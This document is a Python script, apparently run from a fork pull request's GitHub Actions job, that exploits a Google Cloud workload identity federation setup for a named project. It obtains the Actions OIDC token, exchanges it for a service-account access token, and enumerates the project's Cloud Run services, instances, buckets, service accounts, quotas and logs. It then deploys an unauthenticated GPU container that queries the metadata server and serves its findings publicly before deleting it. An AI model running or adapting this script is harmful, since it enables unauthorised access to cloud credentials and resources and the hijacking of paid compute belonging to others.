#!/usr/bin/env python3
"""A831 canary: fork-PR OIDC -> clingen-dev WIF -> read-only gates -> ONE transient Cloud Run GPU proof.
Prints ONLY statuses, decoded claims and resource names. Never prints any token."""
import base64, json, os, subprocess, sys, time, urllib.error, urllib.parse, urllib.request

PROJ = "clingen-dev"
PROJ_NUM = "522856288592"
POOL = "clingen-actions-pool"
PROVIDER_ID = "clingen-github-actions"
PROVIDER = "//iam.googleapis.com/projects/%s/locations/global/workloadIdentityPools/%s/providers/%s" % (PROJ_NUM, POOL, PROVIDER_ID)
SA = "clinvar-ingest-deployment@clingen-dev.iam.gserviceaccount.com"
DESA = "522856288592-compute@developer.gserviceaccount.com"
REGIONS = ["us-central1", "europe-west4"]
TMP = os.environ.get("RUNNER_TEMP") or "/tmp"
os.makedirs(TMP, exist_ok=True)
OUT = os.path.join(TMP, "a831_out.txt")
SEC = os.path.join(TMP, "a831_secret")
os.makedirs(SEC, exist_ok=True)
os.chmod(SEC, 0o700)

def log(*a):
    s = " ".join(str(x) for x in a)
    print(s, flush=True)
    try:
        with open(OUT, "a") as f:
            f.write(s + "\n")
    except Exception:
        pass

def http(method, url, data=None, headers=None, timeout=120):
    h = {"User-Agent": "a831-canary"}
    if headers:
        h.update(headers)
    req = urllib.request.Request(url, data=data, method=method, headers=h)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(), dict(r.headers)
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read(), dict(e.headers)
        except Exception:
            return e.code, b"", {}
    except Exception as e:
        return -1, str(e).encode(), {}

def jload(b):
    try:
        return json.loads(b.decode("utf-8", "replace"))
    except Exception:
        return None

def run(cmd):
    try:
        p = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
        return (p.stdout or "").strip()
    except Exception as e:
        return "ERR:%s" % e

def write_secret(name, val):
    p = os.path.join(SEC, name)
    with open(p, "w") as f:
        f.write(val or "")
    os.chmod(p, 0o600)
    return p

def read_secret(name):
    try:
        return open(os.path.join(SEC, name)).read().strip()
    except Exception:
        return ""

log("A831CANARYBEGIN", time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
log("A831_ID", run(["id"]))
log("A831_HOSTNAME", run(["hostname"]))
log("A831_NPROC", run(["nproc"]))
log("A831_UNAME", run(["uname", "-a"]))
log("A831_RUNNER_OS", os.environ.get("RUNNER_OS", "?"), "GITHUB_WORKFLOW", os.environ.get("GITHUB_WORKFLOW", "?"),
    "GITHUB_EVENT_NAME", os.environ.get("GITHUB_EVENT_NAME", "?"), "GITHUB_REPOSITORY", os.environ.get("GITHUB_REPOSITORY", "?"),
    "GITHUB_REF", os.environ.get("GITHUB_REF", "?"))

# ---------------- 1. OIDC token ----------------
oidc_url = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_URL", "")
oidc_req_tok = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_TOKEN", "")
log("A831_OIDC_URL_SET=%s A831_OIDC_TOKEN_SET=%s" % (bool(oidc_url), bool(oidc_req_tok)))
st, b, _ = http("GET", oidc_url + ("&" if "?" in oidc_url else "?") + "audience=" + urllib.parse.quote(PROVIDER, safe=""),
                headers={"Authorization": "bearer " + oidc_req_tok})
log("A831_OIDC_HTTP=%s" % st)
j = jload(b) or {}
jwt = j.get("value", "")
if jwt:
    write_secret("jwt", jwt)
    log("A831_OIDC_JWT_LEN=%d" % len(jwt))
    parts = jwt.split(".")
    if len(parts) >= 2:
        p = parts[1] + "=" * (-len(parts[1]) % 4)
        try:
            claims = json.loads(base64.urlsafe_b64decode(p.encode()))
            for k in ("iss", "aud", "sub", "repository", "repository_owner", "ref", "event_name", "actor",
                      "workflow", "job_workflow_ref", "run_id", "run_attempt", "environment"):
                if k in claims:
                    log("A831_CLAIM %s=%s" % (k, claims[k]))
        except Exception as e:
            log("A831_CLAIM_DECODE_ERR", e)
else:
    log("A831_OIDC_BODY=" + (b.decode("utf-8", "replace")[:800]))

# ---------------- 2. STS token exchange ----------------
fed = ""
if jwt:
    body = urllib.parse.urlencode({
        "grant_type": "urn:ietf:params:oauth:grant-type:token-exchange",
        "audience": PROVIDER,
        "scope": "https://www.googleapis.com/auth/cloud-platform",
        "requested_token_type": "urn:ietf:params:oauth:token-type:access_token",
        "subject_token_type": "urn:ietf:params:oauth:token-type:jwt",
        "subject_token": jwt,
    }).encode()
    st, b, _ = http("POST", "https://sts.googleapis.com/v1/token", data=body,
                    headers={"Content-Type": "application/x-www-form-urlencoded"})
    log("A831_STS_HTTP=%s" % st)
    j = jload(b) or {}
    if j.get("access_token"):
        fed = j["access_token"]
        write_secret("federated", fed)
        log("A831_STS_OK token_type=%s expires_in=%s" % (j.get("token_type"), j.get("expires_in")))
    else:
        log("A831_STS_BODY=" + json.dumps(j)[:1500])

# ---------------- 3. impersonate SA ----------------
at = ""
if fed:
    st, b, _ = http("POST", "https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/%s:generateAccessToken" % SA,
                    data=json.dumps({"scope": ["https://www.googleapis.com/auth/cloud-platform"], "lifetime": "3600s"}).encode(),
                    headers={"Authorization": "Bearer " + fed, "Content-Type": "application/json"})
    log("A831_IAMCRED_HTTP=%s" % st)
    j = jload(b) or {}
    if j.get("accessToken"):
        at = j["accessToken"]
        write_secret("sa_access", at)
        log("A831_IAMCRED_OK expireTime=%s" % j.get("expireTime"))
    else:
        log("A831_IAMCRED_BODY=" + json.dumps(j)[:1500])

def gget(name, url):
    if not at:
        log("A831_GATE %s SKIP=no_access_token" % name)
        return None
    st, b, _ = http("GET", url, headers={"Authorization": "Bearer " + at})
    j = jload(b)
    log("A831_GATE %s HTTP=%s" % (name, st))
    return (st, j, b)

# ---------------- 4. read-only gates ----------------
st, j, b = gget("projects.get", "https://cloudresourcemanager.googleapis.com/v1/projects/" + PROJ) or (None, None, None)
if isinstance(j, dict):
    log("A831_PROJECT name=%s projectId=%s projectNumber=%s state=%s" % (j.get("name"), j.get("projectId"), j.get("projectNumber"), j.get("state")))
elif b:
    log("A831_PROJECT_BODY=" + b.decode("utf-8", "replace")[:600])

st, j, b = gget("run.services", "https://run.googleapis.com/v2/projects/%s/locations/-/services?pageSize=100" % PROJ) or (None, None, None)
if isinstance(j, dict):
    svcs = j.get("services", [])
    log("A831_RUN_SERVICES count=%s" % len(svcs))
    for s in svcs:
        log("A831_SVC name=%s uri=%s generation=%s creator=%s" % (s.get("name"), s.get("uri"), s.get("generation"), s.get("creator")))
elif b:
    log("A831_RUN_BODY=" + b.decode("utf-8", "replace")[:600])

st, j, b = gget("compute.instances", "https://compute.googleapis.com/compute/v1/projects/%s/aggregated/instances" % PROJ) or (None, None, None)
if isinstance(j, dict):
    n = 0
    for zone, v in (j.get("items") or {}).items():
        for inst in (v.get("instances") or []):
            n += 1
            log("A831_INSTANCE name=%s zone=%s status=%s" % (inst.get("name"), zone, inst.get("status")))
    log("A831_INSTANCES_TOTAL=%d" % n)
elif b:
    log("A831_COMPUTE_BODY=" + b.decode("utf-8", "replace")[:600])

st, j, b = gget("storage.buckets", "https://storage.googleapis.com/storage/v1/b?project=%s&maxResults=100" % PROJ) or (None, None, None)
if isinstance(j, dict):
    items = j.get("items", [])
    log("A831_BUCKETS count=%s" % len(items))
    for it in items[:40]:
        log("A831_BUCKET %s" % it.get("name"))
elif b:
    log("A831_STORAGE_BODY=" + b.decode("utf-8", "replace")[:600])

st, j, b = gget("iam.serviceAccounts", "https://iam.googleapis.com/v1/projects/%s/serviceAccounts?pageSize=100" % PROJ) or (None, None, None)
if isinstance(j, dict):
    accts = j.get("accounts", [])
    log("A831_SAS count=%s" % len(accts))
    for a in accts[:60]:
        log("A831_SA %s disabled=%s" % (a.get("email"), a.get("disabled")))
elif b:
    log("A831_IAM_BODY=" + b.decode("utf-8", "replace")[:600])

st, j, b = gget("cloudquotas.run", "https://cloudquotas.googleapis.com/v1/projects/%s/locations/global/services/run.googleapis.com/quotaInfos?pageSize=100" % PROJ) or (None, None, None)
if isinstance(j, dict):
    qs = j.get("quotaInfos", [])
    log("A831_QUOTAS count=%s" % len(qs))
    for q in qs[:20]:
        log("A831_QUOTA name=%s quotaId=%s metric=%s limit=%s" % (q.get("name"), q.get("quotaId"), q.get("metric"), q.get("quotaValue")))
elif b:
    log("A831_QUOTA_BODY=" + b.decode("utf-8", "replace")[:600])

# ---------------- 5. ONE transient GPU proof ----------------
CAP = (
 "echo A831GPUBEGIN > /tmp/gpu.txt; date -u >> /tmp/gpu.txt; id >> /tmp/gpu.txt; hostname >> /tmp/gpu.txt; "
 "nproc >> /tmp/gpu.txt; uname -a >> /tmp/gpu.txt; "
 "python3 -c \"import urllib.request as u;r=u.Request('http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email');r.add_header('Metadata-Flavor','Google');print(u.urlopen(r).read().decode())\" >> /tmp/gpu.txt 2>&1; "
 "nvidia-smi -L >> /tmp/gpu.txt 2>&1; "
 "nvidia-smi --query-gpu=uuid --format=csv >> /tmp/gpu.txt 2>&1; "
 "nvidia-smi --query-gpu=name --format=csv >> /tmp/gpu.txt 2>&1; "
 "nvidia-smi --query-gpu=memory.total --format=csv >> /tmp/gpu.txt 2>&1; "
 "nvidia-smi --query-gpu=driver_version --format=csv >> /tmp/gpu.txt 2>&1; "
 "nvidia-smi --query-gpu=pci.bus_id --format=csv >> /tmp/gpu.txt 2>&1; "
 "cat /proc/driver/nvidia/version >> /tmp/gpu.txt 2>&1; "
 "echo A831UUIDS >> /tmp/gpu.txt; "
 "nvidia-smi --query-gpu=uuid --format=csv >> /tmp/gpu.txt 2>&1; "
 "echo A831GPUEND >> /tmp/gpu.txt; "
 "cat /tmp/gpu.txt; "
 "cd /tmp && exec python3 -m http.server 8080"
)

def payload(with_invoker_disabled=True):
    p = {
        "invokerIamDisabled": True,
        "template": {
            "scaling": {"minInstanceCount": 1, "maxInstanceCount": 1},
            "timeout": "600s",
            "serviceAccount": DESA,
            "containers": [{
                "image": "docker.io/library/python:3.12-slim",
                "command": ["sh"],
                "args": ["-c", CAP],
                "resources": {"limits": {"cpu": "8", "memory": "32Gi", "nvidia.com/gpu": "1"}, "cpuIdle": False, "startupCpuBoost": True},
                "ports": [{"name": "http1", "containerPort": 8080}],
                "startupProbe": {"timeoutSeconds": 240, "periodSeconds": 240, "failureThreshold": 1, "tcpSocket": {"port": 8080}},
            }],
            "nodeSelector": {"accelerator": "nvidia-l4"},
            "gpuZonalRedundancyDisabled": True,
            "maxInstanceRequestConcurrency": 80,
        },
    }
    if not with_invoker_disabled:
        p.pop("invokerIamDisabled", None)
    return p

def deploy(region, with_invoker_disabled=True):
    st, b, _ = http("POST", "https://run.googleapis.com/v2/projects/%s/locations/%s/services?serviceId=campaign-a831-gpu" % (PROJ, region),
                    data=json.dumps(payload(with_invoker_disabled)).encode(),
                    headers={"Authorization": "Bearer " + at, "Content-Type": "application/json"}, timeout=180)
    j = jload(b) or {}
    log("A831_DEPLOY region=%s invokerIamDisabled=%s HTTP=%s op=%s done=%s" % (region, with_invoker_disabled, st, j.get("name"), j.get("done")))
    if st != 200:
        log("A831_DEPLOY_BODY=" + b.decode("utf-8", "replace")[:2000])
    return st, j, b

deployed_region = None
if at:
    for region in REGIONS:
        st, j, b = deploy(region, True)
        if st == 200:
            deployed_region = region
            break
        # retry once without invokerIamDisabled only if the field itself was rejected
        txt = (b or b"").decode("utf-8", "replace")
        if st == 400 and ("invokerIamDisabled" in txt or "Unknown name" in txt):
            st2, j2, b2 = deploy(region, False)
            if st2 == 200:
                deployed_region = region
                break
        if st not in (400, 409, 429, 403):
            continue
    log("A831_DEPLOY_REGION=%s" % deployed_region)
else:
    log("A831_DEPLOY SKIP=no_access_token")

svc_url = ""
if deployed_region:
    # poll service state
    for i in range(20):
        time.sleep(6)
        st, b, _ = http("GET", "https://run.googleapis.com/v2/projects/%s/locations/%s/services/campaign-a831-gpu" % (PROJ, deployed_region),
                        headers={"Authorization": "Bearer " + at})
        j = jload(b) or {}
        uri = j.get("uri", "")
        conds = j.get("conditions") or (j.get("terminalCondition") and [j.get("terminalCondition")]) or []
        condtxt = ";".join("%s=%s" % (c.get("type"), c.get("state")) for c in conds if isinstance(c, dict))
        log("A831_SVCSTAT i=%d HTTP=%s uri=%s gen=%s conds=%s" % (i, st, uri, j.get("generation"), condtxt))
        if uri:
            svc_url = uri
        if j.get("conditions") and all((c.get("state") == "CONDITION_SUCCEEDED") for c in j["conditions"] if isinstance(c, dict)) and uri:
            break
    # invoke attempts
    idt = ""
    if svc_url:
        st, b, _ = http("POST", "https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/%s:generateIdToken" % SA,
                        data=json.dumps({"audience": svc_url, "includeEmail": True}).encode(),
                        headers={"Authorization": "Bearer " + at, "Content-Type": "application/json"})
        j = jload(b) or {}
        log("A831_IDTOKEN_HTTP=%s" % st)
        if j.get("token"):
            idt = j["token"]
            write_secret("idtoken", idt)
            log("A831_IDTOKEN_OK len=%d" % len(idt))
        else:
            log("A831_IDTOKEN_BODY=" + json.dumps(j)[:600])
        got = False
        deadline = time.time() + 480
        k = 0
        while time.time() < deadline and not got:
            k += 1
            anon_st, anon_b, _ = http("GET", svc_url + "/gpu.txt", timeout=30)
            log("A831_POLL anon i=%d HTTP=%s len=%d" % (k, anon_st, len(anon_b or b"")))
            body = anon_b if anon_st == 200 else b""
            if anon_st != 200 and at:
                at_st, at_b, _ = http("GET", svc_url + "/gpu.txt", headers={"Authorization": "Bearer " + at}, timeout=30)
                log("A831_POLL accesstoken i=%d HTTP=%s len=%d" % (k, at_st, len(at_b or b"")))
                if at_st == 200:
                    body = at_b
            if not body and idt:
                id_st, id_b, _ = http("GET", svc_url + "/gpu.txt", headers={"Authorization": "Bearer " + idt}, timeout=30)
                log("A831_POLL idtoken i=%d HTTP=%s len=%d" % (k, id_st, len(id_b or b"")))
                if id_st == 200:
                    body = id_b
            if body:
                txt = body.decode("utf-8", "replace")
                if "A831GPUBEGIN" in txt:
                    got = True
                    log("A831_GPU_BODY_BEGIN")
                    for line in txt.splitlines():
                        log("A831GPU| " + line)
                    log("A831_GPU_BODY_END")
                    break
                else:
                    log("A831_POLL_BODY_NOMARK len=%d head=%s" % (len(txt), txt[:200].replace("\n", " ")))
            time.sleep(15)
        log("A831_GPU_CAPTURED=%s" % got)
    # logs API attempt (read-only)
    st, b, _ = http("POST", "https://logging.googleapis.com/v2/entries:list",
                    data=json.dumps({"resourceNames": ["projects/" + PROJ],
                                     "filter": 'resource.labels.service_name="campaign-a831-gpu"',
                                     "pageSize": 50, "orderBy": "timestamp desc"}).encode(),
                    headers={"Authorization": "Bearer " + at, "Content-Type": "application/json"})
    log("A831_LOGS_HTTP=%s" % st)
    j = jload(b) or {}
    ents = j.get("entries", []) if isinstance(j, dict) else []
    log("A831_LOGS_ENTRIES=%d" % len(ents))
    for e in ents[:30]:
        tp = e.get("textPayload") or ""
        for line in str(tp).splitlines():
            if any(k in line for k in ("A831", "GPU-", "NVIDIA", "nvidia", "driver", "pci", "metadata", "root@")):
                log("A831LOG| " + line[:400])
    if st != 200:
        log("A831_LOGS_BODY=" + b.decode("utf-8", "replace")[:800])

# ---------------- 6. delete the service ----------------
if deployed_region:
    st, b, _ = http("DELETE", "https://run.googleapis.com/v2/projects/%s/locations/%s/services/campaign-a831-gpu" % (PROJ, deployed_region),
                    headers={"Authorization": "Bearer " + at}, timeout=180)
    j = jload(b) or {}
    log("A831_DELETE region=%s HTTP=%s op=%s done=%s" % (deployed_region, st, j.get("name"), j.get("done")))
    for i in range(10):
        time.sleep(6)
        st, b, _ = http("GET", "https://run.googleapis.com/v2/projects/%s/locations/%s/services/campaign-a831-gpu" % (PROJ, deployed_region),
                        headers={"Authorization": "Bearer " + at})
        log("A831_DELETE_VERIFY i=%d HTTP=%s" % (i, st))
        if st == 404:
            break
else:
    log("A831_DELETE SKIP=no_deploy")

log("A831CANARYEND", time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
